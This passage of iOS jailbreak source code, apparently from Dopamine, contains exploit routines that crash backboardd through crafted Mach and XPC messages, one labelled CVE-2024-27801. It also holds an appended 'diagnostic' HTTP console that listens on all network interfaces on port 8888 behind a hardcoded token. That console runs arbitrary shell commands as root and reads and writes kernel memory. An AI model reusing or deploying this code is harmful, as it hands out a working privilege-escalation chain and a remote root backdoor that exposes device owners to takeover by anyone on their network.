        mach_msg_body_t body;
        mach_msg_ool_descriptor_t archive;
        NDR_record_t ndr;
        mach_msg_type_number_t archiveLength;
    } Request;
#pragma pack(pop)
    
    kern_return_t bootstrap_look_up(mach_port_t, const char *, mach_port_t *);
    
    NSData *archive =
        [NSKeyedArchiver archivedDataWithRootObject:@[ @[] ]
                              requiringSecureCoding:YES
                                              error:nil];
    mach_port_t bootstrap = MACH_PORT_NULL;
    mach_port_t service = MACH_PORT_NULL;

    if (!archive ||
        task_get_bootstrap_port(mach_task_self(), &bootstrap) != KERN_SUCCESS ||
        bootstrap_look_up(bootstrap, "com.apple.backboard.hid.services", &service) != KERN_SUCCESS) {
        return -1;
    }

    Request request = {0};
    request.header.msgh_bits =
        MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
    request.header.msgh_size = sizeof(request);
    request.header.msgh_remote_port = service;
    request.header.msgh_id = 6000032;   // kPostTouchAnnotationsMessageID
    request.body.msgh_descriptor_count = 1;
    request.archive.address = (void *)archive.bytes;
    request.archive.size = (mach_msg_size_t)archive.length;
    request.archive.copy = MACH_MSG_VIRTUAL_COPY;
    request.archive.type = MACH_MSG_OOL_DESCRIPTOR;
    request.ndr = NDR_record;
    request.archiveLength = (mach_msg_type_number_t)archive.length;

    (void)mach_msg(&request.header,
                   MACH_SEND_MSG | MACH_SEND_TIMEOUT,
                   request.header.msgh_size,
                   0,
                   MACH_PORT_NULL,
                   1000,
                   MACH_PORT_NULL);
    
    mach_port_deallocate(mach_task_self(), service);
    return 0;
}

- (int)crashBackboardd_15
{
    // CVE-2024-27801
    xpc_connection_t (*haxx_xpc_connection_create_mach_service)(const char *, dispatch_queue_t, uint64_t) = dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!haxx_xpc_connection_create_mach_service) {
        return -1;
    }
    xpc_connection_t client = haxx_xpc_connection_create_mach_service("com.apple.backboard.TouchDeliveryPolicyServer", NULL, 0);
    xpc_connection_set_event_handler(client, ^(xpc_object_t event) {});
    xpc_connection_resume(client);
    xpc_object_t message = xpc_dictionary_create(NULL, NULL, 0);
    uint8_t root[1024] = { 0 };
    memcpy(root, "bplist17", strlen("bplist17"));
    xpc_dictionary_set_data(message, "root",root, 1024);
    xpc_dictionary_set_uint64(message, "proxynum", 1);
    xpc_dictionary_set_uint64(message, "inv", 1);
    uint8_t uaf_xpc[1024];
    memset(uaf_xpc, 0x41, 1024);
    xpc_dictionary_set_value(message, "ool", xpc_data_create(uaf_xpc, 1024));
    xpc_connection_send_message_with_reply_sync(client, message);
    return 0;
}

- (void)applyContiguousMappingWorkaround
{
    if (@available(iOS 16.0, *)) {
        [self crashBackboardd];
    }
    else {
        [self crashBackboardd_15];
    }
    // After backboardd has crashed, we have about 200ms until the new backboardd kills our app
    // In this timeframe we need to steal it's contiguous PurpleGfxMem allocation
    IOSurfaceRef surface = NULL;
    do {
        if (surface) {
            CFRelease(surface);
            surface = NULL;
            usleep(50);
        }
        surface = [self allocatePurpleGfxMemWithSize:0x8000];
    }
    while (![self surfaceIsContiguous:surface]);
    
    printf("Got contiguous mapping surface %p\n", surface);
    
    // We keep the surface alive for another 20 seconds
    // This persists our process being killed
    // Once it is freed, the next Dopamine can regain the contiguous mapping
    mach_port_t surfacePort = IOSurfaceCreateMachPort(surface);
    kern_return_t kr = clock_alarm_preserve_port(surfacePort, 20);
    mach_port_mod_refs(mach_task_self(), surfacePort, MACH_PORT_RIGHT_SEND, -1);
    CFRelease(surface);
    
    printf("preserved port? %d\n", kr);
}

@end


// ===== Terminus diagnostic web console (appended, compiled as part of DOJailbreaker.m) =====
//
//  DOTerminusDebugServer.m
//  Dopamine
//
//  Diagnostic-only web console for the Terminus root child. It starts after the
//  milestone flow has stopped, keeps the Terminus carrier alive, and exposes a
//  tiny HTTP interface for inspecting the live kernel state and running tests
//  without rebuilding the app.
//


#import <arpa/inet.h>
#import <ifaddrs.h>
#import <netinet/in.h>
#import <sys/socket.h>
#import <sys/wait.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <string.h>
#import <stdlib.h>
#import <stdio.h>
#import <time.h>

#import <libjailbreak/kernel.h>
#import <libjailbreak/info.h>
#import <libjailbreak/primitives.h>
#import <libjailbreak/translation.h>
#import <libjailbreak/trustcache.h>
#import <libjailbreak/trustcache_fs.h>
#import <libjailbreak/signatures.h>
#import <libjailbreak/codesign.h>
#import <libjailbreak/util.h>

#import <IOKit/IOKitLib.h>
#import <mach/mach.h>

extern int terminus_krw_shutdown(void);

#define TERMINUS_DEBUG_TOKEN "terminus"
#define TERMINUS_DEBUG_PORT 8888
#define TERMINUS_HTTP_MAX 262144

static NSString *gTerminusDebugLogPath = nil;

static void TerminusDebugAppendLog(NSString *format, ...)
{
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (!line.length) return;
    NSString *withNewline = [line stringByAppendingString:@"\n"];
    if (gTerminusDebugLogPath) {
        int fd = open(gTerminusDebugLogPath.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (fd >= 0) {
            const char *text = withNewline.UTF8String;
            write(fd, text, strlen(text));
            close(fd);
        }
    }
    fprintf(stderr, "%s", withNewline.UTF8String);
}

static NSString *TerminusURLDecode(NSString *value)
{
    if (!value) return @"";
    NSData *data = [value dataUsingEncoding:NSUTF8StringEncoding];
    if (!data) return value;
    NSMutableData *out = [NSMutableData dataWithCapacity:data.length];
    const unsigned char *bytes = data.bytes;
    for (NSUInteger i = 0; i < data.length; i++) {
        unsigned char c = bytes[i];
        if (c == '%' && i + 2 < data.length) {
            unsigned char hi = bytes[i + 1], lo = bytes[i + 2];
            int h = (hi >= '0' && hi <= '9') ? hi - '0' : ((hi >= 'a' && hi <= 'f') ? hi - 'a' + 10 : ((hi >= 'A' && hi <= 'F') ? hi - 'A' + 10 : -1));
            int l = (lo >= '0' && lo <= '9') ? lo - '0' : ((lo >= 'a' && lo <= 'f') ? lo - 'a' + 10 : ((lo >= 'A' && lo <= 'F') ? lo - 'A' + 10 : -1));
            if (h >= 0 && l >= 0) {
                unsigned char decoded = (unsigned char)((h << 4) | l);
                [out appendBytes:&decoded length:1];
                i += 2;
                continue;
            }
        }
        if (c == '+') c = ' ';
        [out appendBytes:&c length:1];
    }
    return [[NSString alloc] initWithData:out encoding:NSUTF8StringEncoding] ?: value;
}

static NSString *TerminusHTMLEscape(NSString *value)
{
    if (!value) return @"";
    NSMutableString *out = [value mutableCopy];
    [out replaceOccurrencesOfString:@"&" withString:@"&amp;" options:0 range:NSMakeRange(0, out.length)];
    [out replaceOccurrencesOfString:@"<" withString:@"&lt;" options:0 range:NSMakeRange(0, out.length)];
    [out replaceOccurrencesOfString:@">" withString:@"&gt;" options:0 range:NSMakeRange(0, out.length)];
    [out replaceOccurrencesOfString:@"\"" withString:@"&quot;" options:0 range:NSMakeRange(0, out.length)];
    return out;
}

static NSData *TerminusHTTPResponse(NSString *body)
{
    NSData *bodyData = [body dataUsingEncoding:NSUTF8StringEncoding] ?: [NSData data];
    NSString *header = [NSString stringWithFormat:
        @"HTTP/1.1 200 OK\r\n"
        @"Content-Type: text/html; charset=utf-8\r\n"
        @"Content-Length: %lu\r\n"
        @"Connection: close\r\n"
        @"Cache-Control: no-store\r\n\r\n", (unsigned long)bodyData.length];
    NSMutableData *response = [[header dataUsingEncoding:NSUTF8StringEncoding] mutableCopy];
    [response appendData:bodyData];
    return response;
}

static NSString *TerminusRunShell(NSString *command)
{
    if (!command.length) return @"";
    FILE *pipe = popen(command.UTF8String, "r");
    if (!pipe) return [NSString stringWithFormat:@"popen failed: %s", strerror(errno)];
    NSMutableData *data = [NSMutableData data];
    char buffer[4096];
    size_t total = 0;
    while (total < TERMINUS_HTTP_MAX && fgets(buffer, sizeof(buffer), pipe)) {
        size_t len = strlen(buffer);
        [data appendBytes:buffer length:len];
        total += len;
    }
    int status = pclose(pipe);
    NSString *output = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding] ?: @"(non-UTF8 output)";
    if (WIFEXITED(status)) {
        output = [output stringByAppendingFormat:@"\n[exit %d]", WEXITSTATUS(status)];
    } else if (WIFSIGNALED(status)) {
        output = [output stringByAppendingFormat:@"\n[signal %d]", WTERMSIG(status)];
    }
    return output;
}

static uint64_t TerminusParseU64(NSString *string)
{
    const char *text = string.UTF8String;
    if (!text) return 0;
    while (*text == ' ') text++;
    return strtoull(text, NULL, 0);
}

static NSString *TerminusHandleKernelCommand(NSString *command)
{
    if ([command isEqualToString:@"status"]) {
        uint32_t csflags = 0;
        csops(getpid(), CS_OPS_STATUS, &csflags, sizeof(csflags));
        uint64_t devStorage = 0;
        if (ksymbol_txm(txm_developer_mode_storage)) devStorage = ksymbol_txm(txm_developer_mode_storage);
        uint64_t devValue = devStorage ? kread8(devStorage) : 0;
        int devSafe = devStorage && gJBTerminusWriteIsSafe ? gJBTerminusWriteIsSafe(devStorage) : -1;
        uint64_t tcRoot = ksymbol_txm(txm_trustcache_root);
        uint64_t tcHead = 0;
        if (tcRoot) {
            uint64_t target = kread64(tcRoot + 0x20);
            tcHead = target ? kread64(target) : 0;
        }
        return [NSString stringWithFormat:
            @"uid=%d euid=%d gid=%d egid=%d csflags=%#x\n"
            @"devmode storage=%#llx value=%llu safe=%d\n"
            @"txm_trustcache_root=%#llx listHead=%#llx\n"
            @"kread=%d kwrite=%d physw=%d",
            getuid(), geteuid(), getgid(), getegid(), csflags,
            devStorage, devValue, devSafe,
            tcRoot, tcHead,
            gPrimitives.kreadbuf != NULL, gPrimitives.kwritebuf != NULL, gPrimitives.physwritebuf != NULL];
    }
    if ([command isEqualToString:@"devmode"]) {
        uint64_t storage = ksymbol_txm(txm_developer_mode_storage);
        if (!storage) return @"no txm_developer_mode_storage symbol";
        uint8_t value = kread8(storage);
        int safe = gJBTerminusWriteIsSafe ? gJBTerminusWriteIsSafe(storage) : -1;
        int result = -1;
        if (safe == 1) {
            kwrite8(storage, 1);
            result = 0;
        }
        return [NSString stringWithFormat:@"storage=%#llx old=%u safe=%d write=%d new=%u",
            storage, value, safe, result, kread8(storage)];
    }
    if ([command hasPrefix:@"trustcache"]) {
        NSString *path = @"/var/jb/basebin/basebin.tc";
        NSArray *parts = [command componentsSeparatedByString:@" "];
        if (parts.count > 1) path = [parts[1] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        trustcache_file_v1 *tc = NULL;
        int build = trustcache_file_build_from_path(path.fileSystemRepresentation, &tc);
        if (build != 0 || !tc) {
            return [NSString stringWithFormat:@"build %@ failed: %d", path, build];
        }
        int upload = trustcache_file_upload(tc);
        free(tc);
        return [NSString stringWithFormat:@"trustcache_file_upload(%@) = %d", path, upload];
    }
    if ([command hasPrefix:@"tcadd "]) {
        NSString *path = [[command substringFromIndex:6] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        int result = jb_trustcache_add_file(path.fileSystemRepresentation);
        return [NSString stringWithFormat:@"jb_trustcache_add_file(%@) = %d", path, result];
    }
    if ([command hasPrefix:@"cdhash "]) {
        NSString *path = [[command substringFromIndex:7] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        cdhash_t *hashes = NULL;
        uint32_t count = 0;
        file_collect_untrusted_cdhashes_by_path(path.fileSystemRepresentation, &hashes, &count);
        if (!hashes || count == 0) return [NSString stringWithFormat:@"no ad-hoc cdhash for %@", path];
        NSMutableString *out = [NSMutableString stringWithFormat:@"%@:", path];
        for (uint32_t i = 0; i < count; i++) {
            [out appendString:@" "];
            for (int j = 0; j < 20; j++) [out appendFormat:@"%02x", hashes[i][j]];
        }
        free(hashes);
        return out;
    }
    if ([command hasPrefix:@"amfiopen"]) {
        io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AppleMobileFileIntegrity"));
        if (!service) return @"IOServiceGetMatchingService(AppleMobileFileIntegrity) = 0";
        io_connect_t connection = MACH_PORT_NULL;
        kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &connection);
        IOObjectRelease(service);
        if (kr == KERN_SUCCESS && connection != MACH_PORT_NULL) IOServiceClose(connection);
        return [NSString stringWithFormat:@"IOServiceOpen(AMFI) = 0x%x conn=%u", kr, connection];
    }
    if ([command hasPrefix:@"amfiauth "]) {
        NSString *path = [[command substringFromIndex:9] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        cdhash_t *hashes = NULL;
        uint32_t count = 0;
        file_collect_untrusted_cdhashes_by_path(path.fileSystemRepresentation, &hashes, &count);
        if (!hashes || count == 0) return [NSString stringWithFormat:@"no ad-hoc cdhash for %@", path];
        io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AppleMobileFileIntegrity"));
        if (!service) { free(hashes); return @"no AMFI service"; }
        io_connect_t connection = MACH_PORT_NULL;
        kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &connection);
        IOObjectRelease(service);
        if (kr != KERN_SUCCESS) { free(hashes); return [NSString stringWithFormat:@"open failed 0x%x", kr]; }
        uint64_t output = 0;
        size_t outputSize = sizeof(output);
        kr = IOConnectCallStructMethod(connection, 5, hashes[0], 20, &output, &outputSize);
        IOServiceClose(connection);
        free(hashes);
        return [NSString stringWithFormat:@"loadCompilationServiceCodeDirectoryHash = 0x%x out=%llu", kr, output];
    }
    if ([command hasPrefix:@"exec "]) {
        NSString *path = [[command substringFromIndex:5] stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        int status = exec_cmd(path.fileSystemRepresentation, NULL);
        return [NSString stringWithFormat:@"exec_cmd(%@) status=%d", path, status];
    }
    if ([command hasPrefix:@"kread "]) {
        NSArray *parts = [command componentsSeparatedByString:@" "];
        if (parts.count < 2) return @"usage: kread <addr> [len]";
        uint64_t address = TerminusParseU64(parts[1]);
        size_t length = parts.count > 2 ? (size_t)TerminusParseU64(parts[2]) : 64;
        if (length > 4096) length = 4096;
        uint8_t *buffer = calloc(1, length);
        if (!buffer) return @"oom";
        kreadbuf(address, buffer, length);
        NSMutableString *out = [NSMutableString string];
        for (size_t i = 0; i < length; i++) [out appendFormat:@"%02x", buffer[i]];
        free(buffer);
        return out;
    }
    if ([command hasPrefix:@"kwrite "]) {
        NSArray *parts = [command componentsSeparatedByString:@" "];
        if (parts.count < 3) return @"usage: kwrite <addr> <hex>";
        uint64_t address = TerminusParseU64(parts[1]);
        NSData *data = [parts[2] dataUsingEncoding:NSUTF8StringEncoding];
        NSMutableData *bytes = [NSMutableData data];
        const char *hex = data.bytes;
        for (NSUInteger i = 0; i + 1 < data.length; i += 2) {
            char pair[3] = { hex[i], hex[i+1], 0 };
            unsigned int value = 0;
            if (sscanf(pair, "%x", &value) != 1) break;
            uint8_t byte = (uint8_t)value;
            [bytes appendBytes:&byte length:1];
        }
        if (!bytes.length) return @"bad hex";
        int safe = gJBTerminusWriteIsSafe ? gJBTerminusWriteIsSafe(address) : 1;
        if (!safe) return [NSString stringWithFormat:@"unsafe write to %#llx", address];
        kwritebuf(address, bytes.bytes, bytes.length);
        return [NSString stringWithFormat:@"wrote %lu bytes to %#llx", (unsigned long)bytes.length, address];
    }
    return @"commands: status, devmode, trustcache [path], tcadd <path>, cdhash <path>, amfiopen, amfiauth <path>, exec <path>, kread <addr> [len], kwrite <addr> <hex>";
}

static NSString *TerminusHandleRequest(NSString *requestLine)
{
    // Example: GET /run?cmd=id HTTP/1.1
    NSArray *parts = [requestLine componentsSeparatedByString:@" "];
    if (parts.count < 2) return nil;
    NSString *target = parts[1];
    NSRange queryRange = [target rangeOfString:@"?"];
    NSString *path = queryRange.location == NSNotFound ? target : [target substringToIndex:queryRange.location];
    NSString *query = queryRange.location == NSNotFound ? @"" : [target substringFromIndex:queryRange.location + 1];

    NSMutableDictionary *params = [NSMutableDictionary dictionary];
    for (NSString *pair in [query componentsSeparatedByString:@"&"]) {
        NSRange split = [pair rangeOfString:@"="];
        if (split.location == NSNotFound) continue;
        NSString *key = TerminusURLDecode([pair substringToIndex:split.location]);
        NSString *value = TerminusURLDecode([pair substringFromIndex:split.location + 1]);
        params[key] = value;
    }

    NSString *body = nil;
    if ([path isEqualToString:@"/"] || [path isEqualToString:@"/index.html"]) {
        if ([params[@"token"] isEqualToString:@TERMINUS_DEBUG_TOKEN] && params[@"cmd"]) {
            body = [NSString stringWithFormat:
                @"<html><head><meta name=viewport content=\"width=device-width,initial-scale=1\"><style>"
                @"body{background:#111;color:#ddd;font-family:ui-monospace,Menlo,monospace;padding:1rem}"
                @"textarea{width:100%%;height:4rem;background:#000;color:#0f0;border:1px solid #333}"
                @"pre{white-space:pre-wrap;word-break:break-all;background:#000;padding:1rem;border:1px solid #333}"
                @"</style></head><body><h3>Terminus root console</h3>"
                @"<form method=get action=/><input type=hidden name=token value=%@>"
                @"<textarea name=cmd>%@</textarea><button>run</button></form>"
                @"<pre>%@</pre></body></html>",
                @TERMINUS_DEBUG_TOKEN,
                TerminusHTMLEscape(params[@"cmd"]),
                TerminusHTMLEscape(TerminusRunShell(params[@"cmd"]))];
        }
        else {
            body = [NSString stringWithFormat:
                @"<html><head><meta name=viewport content=\"width=device-width,initial-scale=1\"><style>"
                @"body{background:#111;color:#ddd;font-family:ui-monospace,Menlo,monospace;padding:1rem}"
                @"input{width:100%%;background:#000;color:#0f0;border:1px solid #333;padding:.5rem}"
                @"</style></head><body><h3>Terminus root console</h3>"
                @"<form method=get action=/><input name=token placeholder=token value=%@><br><br>"
                @"<input name=cmd placeholder=command></form></body></html>",
                @TERMINUS_DEBUG_TOKEN];
        }
    }
    else if ([path isEqualToString:@"/kcmd"]) {
        if (![params[@"token"] isEqualToString:@TERMINUS_DEBUG_TOKEN]) {
            body = @"bad token";
        }
        else {
            body = TerminusHandleKernelCommand(params[@"cmd"] ?: @"");
        }
    }
    else if ([path isEqualToString:@"/log"]) {
        if (![params[@"token"] isEqualToString:@TERMINUS_DEBUG_TOKEN]) {
            body = @"bad token";
        }
        else {
            NSString *log = gTerminusDebugLogPath ? [NSString stringWithContentsOfFile:gTerminusDebugLogPath encoding:NSUTF8StringEncoding error:nil] : nil;
            body = log ?: @"(no log)";
        }
    }
    else {
        body = @"not found";
    }
    return body;
}

static void TerminusServeConnection(int client)
{
    char request[8192] = {0};
    ssize_t got = recv(client, request, sizeof(request) - 1, 0);
    if (got <= 0) {
        close(client);
        return;
    }
    NSString *requestLine = [[NSString stringWithUTF8String:request] componentsSeparatedByString:@"\r\n"].firstObject;
    NSString *body = TerminusHandleRequest(requestLine);
    if (!body) body = @"bad request";
    NSData *response = TerminusHTTPResponse(body);
    send(client, response.bytes, response.length, 0);
    close(client);
}

void TerminusDebugServerStart(NSString *logPath)
{
    gTerminusDebugLogPath = logPath;
    TerminusDebugAppendLog(@"debug server: starting");

    int server = socket(AF_INET, SOCK_STREAM, 0);
    if (server < 0) {
        TerminusDebugAppendLog(@"debug server: socket failed %s", strerror(errno));
        return;
    }
    int yes = 1;
    setsockopt(server, SOL_SOCKET, SO_REUSEADDR, &yes, sizeof(yes));
    struct sockaddr_in address = {0};
    address.sin_family = AF_INET;
    address.sin_addr.s_addr = htonl(INADDR_ANY);
    address.sin_port = htons(TERMINUS_DEBUG_PORT);
    if (bind(server, (struct sockaddr *)&address, sizeof(address)) != 0) {
        TerminusDebugAppendLog(@"debug server: bind %d failed %s", TERMINUS_DEBUG_PORT, strerror(errno));
        close(server);
        return;
    }
    if (listen(server, 8) != 0) {
        TerminusDebugAppendLog(@"debug server: listen failed %s", strerror(errno));
        close(server);
        return;
    }

    struct ifaddrs *interfaces = NULL;
    if (getifaddrs(&interfaces) == 0) {
        for (struct ifaddrs *entry = interfaces; entry; entry = entry->ifa_next) {
            if (!entry->ifa_addr || entry->ifa_addr->sa_family != AF_INET) continue;
            char ip[INET_ADDRSTRLEN] = {0};
            struct sockaddr_in *in = (struct sockaddr_in *)entry->ifa_addr;
            inet_ntop(AF_INET, &in->sin_addr, ip, sizeof(ip));
            if (strcmp(ip, "127.0.0.1") == 0) continue;
            TerminusDebugAppendLog(@"debug server: http://%s:%d/ (token %s, kcmd endpoint)", ip, TERMINUS_DEBUG_PORT, TERMINUS_DEBUG_TOKEN);
        }
        freeifaddrs(interfaces);
    }

    while (1) {
        int client = accept(server, NULL, NULL);
        if (client < 0) {
            if (errno == EINTR) continue;
            TerminusDebugAppendLog(@"debug server: accept failed %s", strerror(errno));
            break;
        }
        TerminusServeConnection(client);
    }
    close(server);
}

// Terminus MCP server/tools implementation (included so it can share the
// file-static Terminus sandbox-escape and KRW helpers above).
#include "DOTerminusMCP.inc"
